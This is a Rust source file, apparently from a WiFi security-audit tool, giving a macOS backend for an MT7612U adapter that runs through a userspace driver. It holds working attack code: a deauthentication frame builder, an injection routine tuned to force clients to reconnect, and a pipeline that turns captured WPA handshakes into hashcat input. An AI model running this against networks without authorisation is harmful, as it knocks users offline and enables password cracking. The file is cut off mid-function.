//! macOS-native radio backend: Kismet's userspace `uwifi` + hcxtools + local hashcat.
//!
//! WHY THIS EXISTS. The comment at the top of main.rs used to say "no macOS driver exists, so all
//! radio work runs in the Kali guest". That was wrong in an expensive way: it sent every capture
//! through a VM for no reason. What is actually true is that Apple ships no *kernel* driver. The
//! chip can be driven from user space by running the Linux `mt76` driver on libusb, which is what
//! Kismet's bundled `userspace-wifi` tree does and what `~/devel/mt76-osx-goldengate` also does.
//! Verified on this Mac (macOS 27.2, arm64, MT7612U `0e8d:7612`) on 2026-11-29: monitor capture,
//! injection that deassociated a real client, and a `WPA*02` handshake hash - **no root, no VM, no
//! kernel extension**.
//!
//! DIVISION OF LABOUR, the same split as the rest of this tool: Rust orchestrates, the C helper
//! touches the silicon. Nobody should "rewrite uwifi in Rust": the ported kernel driver alone
//! archives as 10.4 MB (`libuwifi_wifi.a`) of mt76x2u register code whose only documentation is the
//! kernel source you would have to read anyway. It has already been written twice - once upstream,
//! once at home.
//!
//! WHAT `uwifi` GIVES US (only these three things):
//!   list     is the adapter present
//!   capture  radiotap pcap of monitor frames; `-c` locks a channel, `-b` hops bands, `-T` duration
//!   inject   replays an 802.11 pcap; with `-w` it ALSO records RX while transmitting
//!
//! Two lessons are baked in below because both cost real debugging time:
//!   * `inject -w` records. Injecting and THEN starting a capture leaves a blind spot exactly where
//!     the reconnect lands - the first TX test did that and produced a false negative.
//!   * Flooding defeats the purpose. 120 deauths at 120 ms gave three EAPOL M1s and ZERO M2: our own
//!     storm collided with the client's handshake. 4 deauths at 300 ms gave a complete M1-M4. So the
//!     default here is low-and-slow.
//!
//! ONE OWNER PER CARD, the failure mode to recognise. If `mt76wland` (or a running Kismet) holds the
//! adapter, every call fails with `could not claim interface 0: Access denied (insufficient
//! permissions)` - which reads exactly like a missing-permission problem and is not one. `contention`
//! runs first and names the owning process, so the operator is not sent to debug libusb.
//!
//! WHAT THIS BACKEND DELIBERATELY DOES NOT DO:
//!   * PMKID capture. It needs an Association Request carrying an RSNXE/PMKID KDE. The injection
//!     primitive is verified on this card; my byte layout for that element is not, and a wrong KDE
//!     fails SILENTLY - the AP simply never emits the PMKID, indistinguishable from a hardened
//!     network - which would corrupt the very verdict this tool exists to produce. Menu 1 on this
//!     backend is therefore a PASSIVE harvest (listen long, transmit nothing) rather than a fake
//!     PMKID attack; run the guest for a real PMKID attempt until the KDE is confirmed on air.
//!   * Anything needing a Linux-only binary (wash, bully, aircrack). WPS is reported "unknown", not
//!     "no", precisely so the verdict cannot downgrade itself because a tool is missing.

use std::fs;
use std::io::{self, Read, Write};
use std::os::unix::fs::PermissionsExt;
use std::path::{Path, PathBuf};
use std::process::{Child, Command, Stdio};
use std::thread::{self, sleep};
use std::time::{Duration, Instant};

use crate::{
    akm_suites, aps_to_json, build_verdict, check_outdir, is_untrusted_ch, make_work, newest,
    normalize_mac, pick_target, pmf_from_rsn_cap, print_verdict, resolve, sanitize, scope_22000,
    suites_to_akm, verify_work_dir, which, write_secure, Akm, Ap, Cfg, Resolution,
};

// ----------------------------------------------------------------- tool discovery

pub struct Tools {
    pub uwifi: PathBuf,
    pub fw: PathBuf,
}

fn is_exec(p: &Path) -> bool {
    fs::metadata(p).map(|m| m.is_file() && m.permissions().mode() & 0o111 != 0).unwrap_or(false)
}

/// uwifi is a dev build inside the Kismet tree, not an installed binary, so accept an explicit
/// override, then PATH, then the known build locations. The firmware directory travels with the
/// binary (`userspace-wifi/firmware`, holding mt7662.bin + mt7662_rom_patch.bin); passing it
/// explicitly is REQUIRED, because the compiled-in FIRMWAREDIR points at a prefix that a rootless
/// build never installed - the first capture attempt failed as "could not open mt76x2-0" for exactly
/// this reason and blamed the USB device.
pub fn discover() -> Result<Tools, String> {
    let mut cands: Vec<PathBuf> = Vec::new();
    if let Ok(p) = std::env::var("UWIFI_BIN") {
        cands.push(PathBuf::from(p));
    }
    for dir in std::env::split_paths(&std::env::var("PATH").unwrap_or_default()) {
        cands.push(dir.join("uwifi"));
    }
    let home = std::env::var("HOME").unwrap_or_default();
    for rel in [
        "devel/kismet-src/kismet/capture_userspace_usb_wifi/userspace-wifi/uwifi",
        "devel/mt76-osx-goldengate/build/uwifi",
    ] {
        cands.push(Path::new(&home).join(rel));
    }
    let uwifi = cands
        .into_iter()
        .find(|p| is_exec(p))
        .ok_or_else(|| "uwifi not found (set UWIFI_BIN=/path/to/uwifi)".to_string())?;
    let fw = std::env::var("UWIFI_FW_DIR")
        .map(PathBuf::from)
        .unwrap_or_else(|_| uwifi.parent().map(|p| p.join("firmware")).unwrap_or_default());
    if !fw.is_dir() {
        return Err(format!("firmware directory not found at {} (set UWIFI_FW_DIR)", fw.display()));
    }
    Ok(Tools { uwifi, fw })
}

/// Name the process that already owns the adapter, if any. Detection is by process, not by libusb
/// error text, because a contention EACCES and a genuine permission EACCES are the same string.
/// Does this `pgrep -fl` line name a process that really holds the USB card? Name matching alone is
/// wrong: `build/sim/mt76wland` is the SIMULATED radio and never opens libusb, so matching on
/// "mt76wland" blocked every native job while the operator was merely running the sim test suite.
/// Verified against a live process table that contained both a real and a sim instance.
pub fn is_real_holder(line: &str) -> bool {
    let l = line.trim();
    !l.is_empty()
        && !l.contains("/sim/")
        && !l.contains("pgrep")
        && !l.contains("wifi-audit")
        && !l.contains("wifi-gui")
}

/// True when a `pgrep -fl` line describes the helper itself running, not some shell whose command
/// text happens to mention it. `pgrep -l` prints "PID name args", so the second field is the process:
/// a `/bin/bash -c '... uwifi capture ...'` line is my own tooling, and reporting it as the holder
/// would send the operator off to kill a process that has nothing to do with the card.
pub fn is_helper_process(line: &str, pat: &str) -> bool {
    let Some(exe) = line.split_whitespace().nth(1) else { return false };
    exe.rsplit('/').next().unwrap_or("") == pat
}

/// Which processes currently own the single-occupancy card, as raw `pgrep` lines.
pub fn holder_lines() -> Vec<String> {
    let mut holders: Vec<String> = Vec::new();
    for pat in ["mt76wland", "kismet_cap_usbwifi", "uwifi"] {
        let Ok(out) = Command::new("pgrep").args(["-fl", pat]).output() else { continue };
        for line in String::from_utf8_lossy(&out.stdout).lines() {
            if line.contains(pat) && is_real_holder(line) && is_helper_process(line, pat) {
                holders.push(line.trim().to_string());
            }
        }
    }
    holders
}

/// The parent pid of a process, as a string, or None if it is gone.
fn parent_of(pid: &str) -> Option<String> {
    let out = Command::new("ps").args(["-o", "ppid=", "-p", pid]).output().ok()?;
    if !out.status.success() {
        return None;
    }
    let s = String::from_utf8_lossy(&out.stdout).trim().to_string();
    if s.is_empty() {
        None
    } else {
        Some(s)
    }
}

/// A helper still running as a child of THIS process is ours - a capture that outlived the run that
/// started it - not somebody else's driver. Counting it as contention would report our own leftover
/// as a foreign holder, which is how this suite read as flaky for a day: the hardware tests need the
/// card one at a time, and the parallel default made them take turns failing.
fn is_own_child(line: &str) -> bool {
    let me = std::process::id().to_string();
    line.split_whitespace()
        .next()
        .map(|pid| parent_of(pid).as_deref() == Some(me.as_str()))
        .unwrap_or(false)
}

pub fn contention() -> Option<String> {
    let mut holders = holder_lines();
    holders.retain(|l| !is_own_child(l));
    if holders.is_empty() {
        return None;
    }
    Some(format!(
        "another userspace driver holds the adapter:\n       {}\n       \
         one process can own the card at a time. stop it (the mt76-up.sh terminal, the Kismet \
         server, or a uwifi capture left running by an interrupted job) and run again.",
        holders.join("\n       ")
    ))
}

/// `uwifi list` prints a fixed-width table: `index interface driver usb-id path speed`. Rows are
/// found by looking for the colon-bearing USB id, not by column index, so a wider product name in a
/// future build cannot shift the id into the wrong slot.
pub fn parse_list(text: &str) -> Vec<(String, String, String)> {
    let mut out = Vec::new();
    for line in text.lines() {
        let f: Vec<&str> = line.split_whitespace().collect();
        if f.len() < 4 || f[0].parse::<u32>().is_err() {
            continue; // header, blank, or a sentence
        }
        let usbid = f.iter().find(|s| s.contains(':') && s.len() == 9 && s.chars().all(|c| c.is_ascii_hexdigit() || c == ':'));
        match usbid {
            Some(id) => out.push((f[1].to_string(), f[2].to_string(), (*id).to_string())),
            None => out.push((f[1].to_string(), f[2].to_string(), String::new())),
        }
    }
    out
}

// ----------------------------------------------------------------- frames and pcap

/// 26-byte 802.11 deauth: FC(c0 00) + duration + A1=client + A2=AP + A3=BSSID + seq + reason 2.
/// No FCS is appended: the card computes it, which is why an injected frame arrives on air with a
/// valid CRC although our bytes stop at 26.
pub fn deauth_frame(dst: [u8; 6], src: [u8; 6], seq: u16) -> Vec<u8> {
    let mut f = Vec::with_capacity(26);
    f.extend_from_slice(&[0xc0, 0x00]);
    f.extend_from_slice(&[0x02, 0x00]);
    f.extend_from_slice(&dst);
    f.extend_from_slice(&src);
    f.extend_from_slice(&src);
    f.extend_from_slice(&((seq & 0x0fff) << 4).to_le_bytes());
    f.extend_from_slice(&2u16.to_le_bytes());
    f
}

/// Classic libpcap, little-endian, linktype 105 (DLT_IEEE802_11).
pub fn write_pcap(frames: &[Vec<u8>]) -> Vec<u8> {
    let mut o = Vec::new();
    o.extend_from_slice(&[0xd4, 0xc3, 0xb2, 0xa1]);
    o.extend_from_slice(&2u16.to_le_bytes());
    o.extend_from_slice(&4u16.to_le_bytes());
    o.extend_from_slice(&0u32.to_le_bytes());
    o.extend_from_slice(&0u32.to_le_bytes());
    o.extend_from_slice(&65535u32.to_le_bytes());
    o.extend_from_slice(&105u32.to_le_bytes());
    for (i, f) in frames.iter().enumerate() {
        o.extend_from_slice(&(1_700_000_000u32 + i as u32).to_le_bytes());
        o.extend_from_slice(&0u32.to_le_bytes());
        o.extend_from_slice(&(f.len() as u32).to_le_bytes());
        o.extend_from_slice(&(f.len() as u32).to_le_bytes());
        o.extend_from_slice(f);
    }
    o
}

/// Read a classic-PCAP 802.11 file back into frames. Used by the round-trip test so the byte layout
/// is verified against our own writer, and by nothing that touches the air.
pub fn read_pcap(b: &[u8]) -> Vec<Vec<u8>> {
    let mut out = Vec::new();
    if b.len() < 24 {
        return out;
    }
    let be = b[0..4] == [0xa1, 0xb2, 0xc3, 0xd4];
    let n32 = |x: &[u8]| -> u32 {
        if be { u32::from_be_bytes([x[0], x[1], x[2], x[3]]) } else { u32::from_le_bytes([x[0], x[1], x[2], x[3]]) }
    };
    if n32(&b[20..24]) != 105 {
        return out; // not 802.11: refuse rather than mis-slice
    }
    let mut i = 24usize;
    while i + 16 <= b.len() {
        let incl = n32(&b[i + 8..i + 12]) as usize;
        if incl == 0 || incl > 65535 || i + 16 + incl > b.len() {
            break;
        }
        out.push(b[i + 16..i + 16 + incl].to_vec());
        i += 16 + incl;
    }
    out
}

pub fn parse_mac6(s: &str) -> Option<[u8; 6]> {
    let n = normalize_mac(s)?;
    let b: Vec<u8> = n.split(':').filter_map(|o| u8::from_str_radix(o, 16).ok()).collect();
    if b.len() == 6 {
        let mut a = [0u8; 6];
        a.copy_from_slice(&b);
        Some(a)
    } else {
        None
    }
}

/// The individual/group bit is the LOW bit of the first octet. A broadcast or multicast SA is not a
/// station, and offering one as a deauth target hands the operator an address that cannot answer -
/// or, worse, a broadcast that takes out every client including our own uplink.
pub fn is_individual(mac: &[u8; 6]) -> bool {
    mac[0] & 1 == 0 && *mac != [0, 0, 0, 0, 0, 0] && *mac != [0xff; 6]
}

// ----------------------------------------------------------------- frequency / channel

pub fn freq_to_channel(f: u32) -> u32 {
    match f {
        0 => 0,
        2484 => 14,
        2412..=2472 => (f - 2407) / 5,
        4910..=4990 => (f - 4000) / 5,
        5170..=5895 => (f - 5000) / 5,
        5955..=7115 => (f - 5950) / 5 + 1,
        _ => 0,
    }
}

pub fn channel_to_freq(c: u32) -> Option<u32> {
    match c {
        1..=13 => Some(2407 + 5 * c),
        14 => Some(2484),
        36..=177 if c % 4 == 0 => Some(5000 + 5 * c),
        _ => None,
    }
}

// ----------------------------------------------------------------- survey decoding

/// `radiotap.dbm_antsignal` renders one value per chain ("-24,-25,-28"). airodump's PWR column is the
/// best signal seen, so take the maximum (least negative) instead of whichever chain came first.
pub fn signal_of(list: &str) -> Option<i32> {
    list.split(',').filter_map(|v| v.trim().parse::<i32>().ok()).max()
}

/// tshark renders `wlan.ssid` as HEX. That suits us: an SSID is 0-32 arbitrary octets, and hex means
/// no lossy UTF-8 guessing happens before we apply our OWN rules. The rejection predicate is the one
/// parse_ap_row uses, so the two backends cannot disagree about a hostile ESSID.
pub fn decode_ssid(hex: &str) -> Option<String> {
    let h = hex.trim();
    if h.is_empty() {
        return Some(String::new()); // cloaked APs are legitimately nameless
    }
    if h.len() > 64 || !h.len().is_multiple_of(2) || !h.chars().all(|c| c.is_ascii_hexdigit()) {
        return None;
    }
    let mut b = Vec::with_capacity(h.len() / 2);
    for i in (0..h.len()).step_by(2) {
        b.push(u8::from_str_radix(&h[i..i + 2], 16).ok()?);
    }
    if b.len() > 32 {
        return None;
    }
    let s = String::from_utf8_lossy(&b).into_owned();
    if s.chars().any(is_untrusted_ch) {
        return None;
    }
    Some(s)
}

pub fn hex_u32(s: &str) -> Option<u32> {
    let t = s.trim().trim_start_matches("0x").trim_start_matches("0X");
    if t.is_empty() {
        return None;
    }
    u32::from_str_radix(t, 16).ok()
}

/// `wlan.fc.type_subtype` is `(type << 4) | subtype`: 0x08 beacon, 0x05 probe response, 0x0b auth,
/// 0x0c deauth, 0x24/0x28 data. Getting this wrong silently classifies every data frame as
/// management and the station list comes back empty.
const TS_BEACON: u16 = 0x08;
const TS_PROBERESP: u16 = 0x05;
pub fn is_data(type_subtype: u16) -> bool {
    type_subtype & 0xf0 == 0x20
}
pub fn is_mgmt(type_subtype: u16) -> bool {
    type_subtype & 0xf0 == 0x00
}

/// One decoded tshark row.
pub struct Row {
    pub type_subtype: u16,
    pub bssid: String,
    pub src: String,
    pub ssid: Option<String>,
    pub akms: String,
    pub caps: Option<u32>,
    pub chan: u32,
    pub signal: Option<i32>,
}

/// Parse tshark's tab-separated fields. Order is fixed by `survey_fields()` below. A row whose MAC
/// fields are not MAC-shaped is DROPPED, never repaired: a shifted column would put an ESSID into
/// the BSSID slot and let attacker-controlled bytes reach a field the deauth is built from.
pub fn parse_rows(text: &str) -> Vec<Row> {
    let mut out = Vec::new();
    for line in text.lines() {
        let f: Vec<&str> = line.split('\t').collect();
        if f.len() < 8 {
            continue;
        }
        let Some(ts) = hex_u32(f[0]) else { continue };
        let Some(bssid) = normalize_mac(f[1]) else { continue };
        let Some(src) = normalize_mac(f[2]) else { continue };
        out.push(Row {
            type_subtype: ts as u16,
            bssid,
            src,
            ssid: decode_ssid(f[3]),
            akms: f[4].trim().to_string(),
            caps: hex_u32(f[5]),
            chan: f[6].trim().parse::<u32>().ok().map(freq_to_channel).unwrap_or(0),
            signal: signal_of(f[7]),
        });
    }
    out
}

/// AKM suite list + RSN capabilities -> the same (privacy, akm, raw_akm) vocabulary airodump's CSV
/// produces, so ap_to_json and build_verdict need no native special case. Unparseable input yields
/// empty strings, i.e. "unknown", never a guess.
pub fn posture(akms: &str) -> (String, String, String) {
    let t = akms.trim();
    if t.is_empty() {
        return (String::new(), String::new(), String::new());
    }
    let akm = suites_to_akm(akm_suites(t));
    let raw = t.to_string();
    let (privacy, tok) = match akm {
        Akm::PsK => ("WPA2", "PSK"),
        Akm::Sae => ("WPA3", "SAE"),
        Akm::Transition => ("WPA2/WPA3", "PSK/SAE"),
        Akm::Eap => ("WPA2", "EAP"),
        Akm::Open => ("OPEN", "none"),
        Akm::Unknown => ("", ""),
    };
    (privacy.to_string(), tok.to_string(), raw)
}

/// Rows -> (APs, stations). An AP is the union of its beacon and probe-response views, keeping the
/// strongest signal and preferring a row that actually carried RSN - so one spoofed empty-parameters
/// beacon cannot erase the security posture of a real network. Stations are addresses seen
/// transmitting data frames on that BSS.
pub fn survey_from_rows(rows: &[Row]) -> (Vec<Ap>, Vec<(String, String)>) {
    let mut aps: Vec<Ap> = Vec::new();
    let mut stas: Vec<(String, String)> = Vec::new();
    // channel votes per BSSID. radiotap reports the frequency the RADIO was tuned to, so during a
    // hopping survey one AP is heard on its neighbours too (observed on air: one BSSID at 2432, 2437
    // AND 2442). Taking the first-seen channel can lock the deauth capture on a frequency where the
    // AP is not, which then reads as "no client seen". The modal channel is the one it lives on.
    let mut chan_votes: Vec<(String, std::collections::BTreeMap<u32, u32>)> = Vec::new();

    for r in rows {
        if is_data(r.type_subtype) {
            if let (Some(mac), Some(_b)) = (parse_mac6(&r.src), parse_mac6(&r.bssid)) {
                let e = (r.src.clone(), r.bssid.clone());
                if is_individual(&mac) && r.bssid != r.src && !stas.contains(&e) {
                    stas.push(e);
                }
            }
            continue;
        }
        if !is_mgmt(r.type_subtype) {
            continue; // control frames carry no BSS information
        }
        if r.type_subtype != TS_BEACON && r.type_subtype != TS_PROBERESP {
            continue;
        }
        let Some(essid) = r.ssid.clone() else { continue };
        if r.chan != 0 {
            if let Some((_, m)) = chan_votes.iter_mut().find(|(b, _)| *b == r.bssid) {
                *m.entry(r.chan).or_insert(0) += 1;
            } else {
                let mut m = std::collections::BTreeMap::new();
                m.insert(r.chan, 1);
                chan_votes.push((r.bssid.clone(), m));
            }
        }
        if let Some(existing) = aps.iter_mut().find(|a| a.bssid == r.bssid) {
            if existing.raw_akm.is_empty() && !r.akms.is_empty() {
                let (p, a, raw) = posture(&r.akms);
                existing.privacy = p;
                existing.akm = a;
                existing.raw_akm = raw;
            }
            let better = match (existing.signal, r.signal) {
                (_, None) => false,
                (None, Some(_)) => true,
                (Some(x), Some(y)) => y > x,
            };
            if better {
                existing.signal = r.signal;
            }
            if existing.channel == 0 && r.chan != 0 {
                existing.channel = r.chan;
            }
            if existing.essid.is_empty() && !essid.is_empty() {
                existing.essid = essid;
            }
        } else {
            let (privacy, akm, raw_akm) = posture(&r.akms);
            aps.push(Ap {
                bssid: r.bssid.clone(),
                channel: r.chan,
                privacy,
                // tshark's wlan dissector exposes no RSN pairwise-cipher field under this name, and
                // inventing "CCMP" from the AKM would be a guess about the data plane.
                cipher: String::new(),
                akm,
                raw_akm,
                signal: r.signal,
                essid,
            });
        }
    }
    for a in aps.iter_mut() {
        if let Some((_, m)) = chan_votes.iter().find(|(b, _)| *b == a.bssid) {
            // ties resolve to the HIGHER channel (ascending BTreeMap + max_by_key keeps the last
            // maximum), so two runs of the same capture cannot disagree about where the AP lives
            if let Some((ch, _)) = m.iter().max_by_key(|(_, n)| **n) {
                a.channel = *ch;
            }
        }
    }
    // Mesh backhaul and bridging make AP-side addresses appear as frame sources, so the raw station
    // list contains BSSIDs. Observed live: a 30-entry client list for one BSS included three other
    // nodes' MACs. An AP is not a client, and offering one in the picker invites a deauth aimed at
    // infrastructure rather than a station, so drop any address that is itself a BSS in this survey.
    let bssids: std::collections::BTreeSet<&str> = aps.iter().map(|a| a.bssid.as_str()).collect();
    stas.retain(|(c, _)| !bssids.contains(c.as_str()));
    aps.sort_by(|a, b| b.signal.unwrap_or(-999).cmp(&a.signal.unwrap_or(-999)));
    (aps, stas)
}

/// The exact tshark field list, in the order parse_rows expects. One place, so a rename cannot drift
/// between the query and the parser (which would silently shift every column).
pub fn survey_fields() -> Vec<&'static str> {
    vec![
        "-T", "fields",
        "-e", "wlan.fc.type_subtype",
        "-e", "wlan.bssid",
        "-e", "wlan.sa",
        "-e", "wlan.ssid",
        "-e", "wlan.rsn.akms",
        "-e", "wlan.rsn.capabilities",
        "-e", "radiotap.channel.freq",
        "-e", "radiotap.dbm_antsignal",
    ]
}

pub const SURVEY_FILTER: &str =
    "wlan.fc.type_subtype==0x08 || wlan.fc.type_subtype==0x05 || wlan.fc.type==2";

// ----------------------------------------------------------------- bounded process runner

/// Read a child pipe to the end on its own thread. Binary-safe: monitor captures contain arbitrary
/// octets, so a lossy decode is deliberate and a UTF-8 error must never abort a survey.
fn drain<R: Read + Send + 'static>(mut pipe: Option<R>) -> thread::JoinHandle<String> {
    thread::spawn(move || {
        let mut buf = Vec::new();
        if let Some(p) = pipe.as_mut() {
            let _ = p.read_to_end(&mut buf);
        }
        String::from_utf8_lossy(&buf).into_owned()
    })
}

/// main.rs's `run()` wraps with coreutils `timeout`, which macOS does not ship. TERM-then-KILL with
/// our own deadline instead; uwifi also needs a generous margin because a firmware load can take a
/// few seconds before the first frame.
///
/// The pipes are drained on their OWN threads, not after the wait. That is not an optimisation:
/// reading only once the child exits deadlocks on any output bigger than the pipe buffer (~64 KB) -
/// the child blocks in write(), never exits, and the deadline fires with a bogus "timed out". A
/// tshark survey over a busy channel is exactly that size, and it did happen: the integration test
/// below hung for the full 300 s on a capture that processes in about a second.
fn capped(prog: &Path, args: &[String], deadline: Duration) -> (String, String, bool) {
    let mut child: Child = match Command::new(prog)
        .args(args)
        .stdin(Stdio::null())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
    {
        Ok(c) => c,
        Err(e) => return (String::new(), format!("cannot run {}: {e}", prog.display()), false),
    };
    let ot = drain(child.stdout.take());
    let et = drain(child.stderr.take());
    let start = Instant::now();
    let mut status: Option<std::process::ExitStatus> = None;
    let mut timed_out = false;
    loop {
        match child.try_wait() {
            Ok(Some(st)) => {
                status = Some(st);
                break;
            }
            Ok(None) => {
                if start.elapsed() > deadline {
                    let _ = child.kill();
                    timed_out = true;
                    break;
                }
                sleep(Duration::from_millis(100));
            }
            Err(_) => break,
        }
    }
    // joining is safe once the child is gone: both pipes see EOF
    let _ = child.wait();
    let o = ot.join().unwrap_or_default();
    let e = et.join().unwrap_or_default();
    if timed_out {
        return (o, format!("timed out after {}s", deadline.as_secs()), false);
    }
    // the exit status still matters: tshark with a bad field name exits non-zero and prints a
    // one-line complaint, and treating that as "an empty but successful survey" is the silent
    // no-op this tool has been burned by before.
    (o, e, status.map(|s| s.success()).unwrap_or(false))
}

fn uwifi_args(t: &Tools, tail: &[String], chan: Option<u32>, country: &str) -> Vec<String> {
    // Global options go BEFORE the subcommand - that is the form verified on this machine:
    //   uwifi -F <fw> -C PL -c 1 inject -r frames.pcap -w out.pcap
    let mut v: Vec<String> = vec!["-F".to_string(), t.fw.display().to_string()];
    let cc = country.trim();
    if !cc.is_empty() && cc.len() <= 2 && cc.chars().all(|c| c.is_ascii_alphabetic()) {
        v.push("-C".to_string());
        v.push(cc.to_ascii_uppercase());
    }
    if let Some(c) = chan {
        v.push("-c".to_string());
        v.push(c.to_string());
    }
    v.extend(tail.iter().cloned());
    v
}

/// Passive monitor capture to a radiotap pcap. `chan` locks one channel; None hops 2.4 + 5 GHz.
pub fn capture(t: &Tools, chan: Option<u32>, secs: u64, country: &str, out: &Path) -> Result<RadioStats, String> {
    let _ = fs::remove_file(out); // a leftover pcap from a previous run would read as success
    let mut tail: Vec<String> = vec![
        "capture".to_string(),
        "-T".to_string(),
        secs.to_string(),
        "-w".to_string(),
        out.display().to_string(),
    ];
    if chan.is_none() {
        tail.push("-b".to_string());
        tail.push("2,5".to_string());
    }
    let args = uwifi_args(t, &tail, chan, country);
    let (uout, uerr, _) = capped(&t.uwifi, &args, Duration::from_secs(secs + 60));
    if !out.exists() {
        // uwifi creates the pcap LAZILY, on the first frame. So a missing file has at least three
        // completely different meanings, and I personally drew the wrong conclusion from this twice
        // in one day (I "proved" PL refused channel 124, when in fact the channel had simply been
        // empty, and earlier the same symptom was a contended device). Never report a bare "no file".
        if let Some(hint) = contention() {
            return Err(hint);
        }
        let low = uerr.to_ascii_lowercase();
        let device_words = [
            "could not open", "claim", "access denied", "no such device", "probe failed",
            "firmware", "not supported", "busy",
        ];
        if device_words.iter().any(|w| low.contains(w)) {
            return Err(format!(
                "adapter unavailable: {}",
                uerr.lines().find(|l| !l.trim().is_empty()).unwrap_or("(no message)")
            ));
        }
        let where_ = match chan {
            Some(c) => format!("channel {c}"),
            None => "the hopped bands".to_string(),
        };
        return Err(format!(
            "no frames were heard on {where_} in {secs}s. the adapter opened normally, so this is an \
             empty channel rather than a fault or a blocked country code. re-survey wide (--chan 0) \
             before drawing a conclusion about the target."
        ));
    }
    let mut stats = parse_uwifi_summary(&uout);
    // The driver writes frames it knows are corrupt straight into the pcap. Measured here: 584 of
    // 4796 frames in a 60 s window carried the bad-FCS flag, and EVERY auth, (re)association and
    // EAPOL frame in that capture was one of them - the "clients are joining but no handshake"
    // reading was pure bit error. Remove them before anything counts or converts.
    stats.dropped = sanitize_pcap(out) as u64;
    Ok(stats)
}

/// Transmit the frames in `frames` while recording RX into `out`, in ONE process.
/// Rate to inject at, in Mbps. Management frames are normally sent at the lowest legacy rate for a
/// reason: a deauth the AP cannot decode is indistinguishable from one it ignored. 6 Mbps is the
/// lowest OFDM rate and is valid on both bands. Override with $WIFI_AUDIT_TX_RATE; an unparsable or
/// out-of-range value is dropped rather than forwarded.
/// Validate a requested transmit rate. Split from the environment read so the rule is testable
/// without mutating process state (which would race the other tests). Anything unparsable falls back
/// to 6 Mbps rather than being forwarded to uwifi, where it would either error out or, worse, be
/// silently ignored and leave us wondering why the deauth did nothing.
pub fn tx_rate_from(raw: Option<&str>) -> String {
    let Some(t) = raw.map(str::trim).filter(|t| !t.is_empty()) else {
        return DEFAULT_TX_RATE.to_string();
    };
    let numeric = t.len() <= 4 && t.chars().all(|c| c.is_ascii_digit() || c == '.');
    if numeric && t.parse::<f32>().map(|r| (1.0..=54.0).contains(&r)).unwrap_or(false) {
        return t.to_string();
    }
    eprintln!("wifi-audit: ignoring WIFI_AUDIT_TX_RATE='{t}' (want a legacy rate in Mbps, 1-54)");
    DEFAULT_TX_RATE.to_string()
}

pub const DEFAULT_TX_RATE: &str = "6";

pub fn tx_rate() -> String {
    tx_rate_from(std::env::var("WIFI_AUDIT_TX_RATE").ok().as_deref())
}

pub fn inject_record(
    t: &Tools,
    chan: u32,
    country: &str,
    frames: &Path,
    frame_count: usize,
    interval_ms: u64,
    out: &Path,
) -> Result<String, String> {
    let _ = fs::remove_file(out);
    let mut tail: Vec<String> = vec![
        "inject".to_string(),
        "-r".to_string(),
        frames.display().to_string(),
        "-n".to_string(),
        "0".to_string(), // 0 = until the replay file is exhausted, not forever
        "-i".to_string(),
        interval_ms.to_string(),
        "-w".to_string(),
        out.display().to_string(),
    ];
    tail.push("-R".to_string());
    tail.push(tx_rate());
    let args = uwifi_args(t, &tail, Some(chan), country);
    let budget = Duration::from_millis(interval_ms * frame_count as u64 + 60_000);
    let (o, e, _) = capped(&t.uwifi, &args, budget);
    if !out.exists() {
        return Err(match contention() {
            Some(hint) => hint,
            None => format!(
                "inject produced no capture: {}",
                e.lines().find(|l| l.contains("claim") || l.contains("could not open")).or(e.lines().next()).unwrap_or("")
            ),
        });
    }
    sanitize_pcap(out);
    Ok(o)
}

/// What the hardware said about our transmission: `sent N frames in T s, S status reports, A acked`.
/// The ACK count is the only positive evidence that a frame reached the station we aimed at, so it
/// belongs in the report: 0 acked with the target clearly audible means our side of the link is not
/// being heard, which is a different problem from a station that receives the frame and ignores it.
pub fn parse_tx_ack(text: &str) -> Option<(u64, u64)> {
    let line = text.lines().find(|l| l.contains("status reports") && l.contains("acked"))?;
    let f: Vec<&str> = line.split_whitespace().collect();
    let num_before = |word: &str| -> Option<u64> {
        // The driver's line is punctuated ("4 status reports, 0 acked,"), so compare on the word
        // with its comma removed. Skipping this makes every real run read as "not reported".
        // position(), not rposition(): the same line ends with "received 4902 frames", and searching
        // backwards finds that number instead of the one we sent.
        let i = f.iter().position(|w| w.trim_end_matches(',') == word)?;
        if i == 0 {
            return None;
        }
        f[i - 1].trim_end_matches(',').parse::<u64>().ok()
    };
    let sent = num_before("frames")?;
    let acked = num_before("acked")?;
    Some((sent, acked))
}

// ----------------------------------------------------------------- hashing

/// pcap files -> hashcat 22000 text. hcxpcapngtool reads FILES and never touches a radio, which is
/// why this half of the pipeline was already host-agnostic and is reused from the Linux path as-is.
pub fn to_22000(pcaps: &[&Path], work: &Path) -> (String, String) {
    let all = work.join("native.all");
    let _ = fs::remove_file(&all);
    let mut args: Vec<String> = vec!["-o".to_string(), all.display().to_string()];
    args.extend(pcaps.iter().map(|p| p.display().to_string()));
    let (o, e, _) = capped(&PathBuf::from("hcxpcapngtool"), &args, Duration::from_secs(180));
    (fs::read_to_string(&all).unwrap_or_default(), format!("{o}{e}"))
}

// ----------------------------------------------------------------- actions

/// Outcome of deciding which station to unicast-deauth.
#[derive(Debug, PartialEq)]
pub enum ClientPick {
    /// (mac, true when it was inferred because the operator gave no pick)
    Chosen(String, bool),
    NoneObserved,
    NotOnTarget(String),
}

/// The operator's pick wins over "whatever the survey listed first", and a pick that was not seen on
/// THIS BSS is refused rather than substituted - deauthing an address that belongs to a neighbouring
/// network is the wrong attack, and group addresses are refused outright because a "unicast" frame to
/// one is a broadcast that drops every client including our own uplink.
pub fn choose_client(pick: &str, clients: &[String]) -> Result<ClientPick, String> {
    let pick = pick.trim();
    if pick.is_empty() {
        return Ok(match clients.first() {
            Some(c) => ClientPick::Chosen(c.clone(), true),
            None => ClientPick::NoneObserved,
        });
    }
    let Some(m) = parse_mac6(pick) else {
        return Err(format!("client address is not a MAC: {pick}"));
    };
    if !is_individual(&m) {
        return Err(format!("refusing to treat {pick} as a single station: it is a group address"));
    }
    let want = normalize_mac(pick).unwrap_or_default();
    if clients.iter().any(|c| c == &want) {
        Ok(ClientPick::Chosen(want, false))
    } else {
        Ok(ClientPick::NotOnTarget(want))
    }
}

/// Listen briefly on the channel we are about to transmit from and require the target to be there.
/// Beacons arrive ~10×/second, so a 4 s window either hears the BSSID or it genuinely is not on that
/// frequency; the failure message says what WAS heard, which is the difference between "wrong channel"
/// and "target asleep".
fn preflight_channel(t: &Tools, chan: u32, target: &str, country: &str, work: &Path) -> Result<(), String> {
    if chan == 0 {
        return Err("no channel to lock for the target; survey it first or pass --chan".to_string());
    }
    let pre = work.join("preflight.pcap");
    capture(t, Some(chan), 4, country, &pre)
